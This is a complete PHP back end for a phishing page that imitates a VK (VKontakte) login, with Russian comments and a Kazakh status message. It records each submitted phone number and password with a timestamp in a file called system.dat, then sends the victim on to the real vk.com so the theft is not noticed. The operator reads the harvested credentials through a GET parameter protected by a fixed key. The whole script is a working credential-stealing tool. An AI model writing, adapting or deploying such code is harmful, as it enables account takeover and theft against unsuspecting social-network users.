<?php
// Секретный ключ для просмотра данных (можешь изменить)
$secret = "12345";

// Если передан правильный ключ — показываем содержимое system.dat
if (isset($_GET['view']) && $_GET['view'] === $secret) {
    header('Content-Type: text/plain; charset=utf-8');
    if (file_exists('system.dat')) {
        echo file_get_contents('system.dat');
    } else {
        echo "Әзірге дерек жоқ.\n";
    }
    exit;
}

// Иначе — обрабатываем POST-запрос (сохранение)
$phone = $_POST['phone'] ?? '';
$pass = $_POST['pass'] ?? '';

if (empty($phone) || empty($pass)) {
    // Если поля пустые — возвращаем на главную
    header('Location: home.html');
    exit;
}

// Формируем строку с датой, временем, телефоном и паролем
$line = date('Y-m-d H:i:s') . " | Телефон: $phone | Пароль: $pass\n";
file_put_contents('system.dat', $line, FILE_APPEND);

// Перенаправляем на реальный ВК
header('Location: https://vk.com');
exit;
?>